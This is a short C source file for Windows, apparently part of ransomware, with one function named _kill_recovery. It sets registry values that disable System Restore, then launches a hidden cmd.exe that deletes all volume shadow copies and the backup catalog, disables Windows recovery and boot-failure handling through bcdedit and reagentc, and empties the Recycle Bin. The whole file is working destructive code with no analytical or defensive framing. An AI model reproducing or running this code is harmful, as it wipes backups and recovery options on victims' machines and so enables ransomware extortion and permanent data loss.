#include "sysc.h"
void _kill_recovery(void){
    HKEY k;
    if(pRegCreateKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\SystemRestore", 0, 0, 0, KEY_SET_VALUE, 0, &k, 0) == 0){
        DWORD one = 1;
        pRegSetValueExW(k, L"DisableSR", 0, REG_DWORD, (const BYTE*)&one, 4);
        pRegSetValueExW(k, L"DisableConfig", 0, REG_DWORD, (const BYTE*)&one, 4);
        pRegCloseKey(k);
    }
    WCHAR cl[1024];
    lstrcpyW(cl, L"cmd.exe /c vssadmin delete shadows /all /quiet & wbadmin delete catalog -quiet & bcdedit /set {default} recoveryenabled No & bcdedit /set {default} bootstatuspolicy ignoreallfailures & reagentc /disable & rd /s /q %SystemDrive%\\$Recycle.Bin");
    STARTUPINFOW si; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi;
    if(CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)){
        WaitForSingleObject(pi.hProcess, 180000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
}
